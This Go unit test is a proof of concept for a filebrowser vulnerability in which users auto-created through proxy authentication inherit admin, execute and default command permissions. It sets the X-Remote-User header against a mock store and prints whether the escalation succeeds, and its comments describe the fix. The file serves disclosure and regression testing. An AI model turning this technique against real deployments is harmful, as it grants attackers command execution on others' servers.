package auth

import (
	"fmt"
	"net/http"
	"testing"

	fberrors "github.com/filebrowser/filebrowser/v2/errors"
	"github.com/filebrowser/filebrowser/v2/settings"
	"github.com/filebrowser/filebrowser/v2/users"
)

// PoC for CVE-2026-35607 / GHSA (proxy-auth auto-provisioned users inherit
// Execute permission and Commands). The signup handler was fixed to strip
// Execute/Commands/Admin from auto-provisioned accounts, but ProxyAuth.Auth ->
// createUser applies the global Defaults without that restriction. So a user
// auto-created on first proxy-auth login inherits Execute + the admin's default
// command list. The fix adds user.Perm.Admin/Execute=false and Commands=[]{}.

type pocMockUserStore struct {
	users map[string]*users.User
}

func (m *pocMockUserStore) Get(_ string, id interface{}) (*users.User, error) {
	if v, ok := id.(string); ok {
		if u, ok := m.users[v]; ok {
			return u, nil
		}
	}
	return nil, fberrors.ErrNotExist
}
func (m *pocMockUserStore) Gets(_ string) ([]*users.User, error)   { return nil, nil }
func (m *pocMockUserStore) Update(_ *users.User, _ ...string) error { return nil }
func (m *pocMockUserStore) Save(user *users.User) error {
	m.users[user.Username] = user
	return nil
}
func (m *pocMockUserStore) Delete(_ interface{}) error { return nil }
func (m *pocMockUserStore) LastUpdate(_ uint) int64    { return 0 }

func TestPocOracleProxyAuthInheritsExecute(t *testing.T) {
	store := &pocMockUserStore{users: make(map[string]*users.User)}
	srv := &settings.Server{Root: t.TempDir()}

	s := &settings.Settings{
		Key:        []byte("key"),
		AuthMethod: MethodProxyAuth,
		Defaults: settings.UserDefaults{
			Perm: users.Permissions{
				Admin:    true,
				Execute:  true,
				Create:   true,
				Rename:   true,
				Modify:   true,
				Delete:   true,
				Share:    true,
				Download: true,
			},
			Commands: []string{"git", "ls", "cat", "id"},
		},
	}

	auth := ProxyAuth{Header: "X-Remote-User"}
	req, _ := http.NewRequest(http.MethodGet, "/", http.NoBody)
	req.Header.Set("X-Remote-User", "newproxyuser")

	user, err := auth.Auth(req, store, s, srv)
	if err != nil {
		t.Fatalf("Auth() error: %v", err)
	}

	fmt.Printf("auto-provisioned proxy user: Admin=%v Execute=%v Commands=%v\n",
		user.Perm.Admin, user.Perm.Execute, user.Commands)

	// Vulnerable: auto-provisioned proxy user inherits execution capabilities
	// from admin defaults, which the signup path explicitly forbids.
	if user.Perm.Execute || len(user.Commands) > 0 || user.Perm.Admin {
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Println("POC_BLOCKED")
	}
}
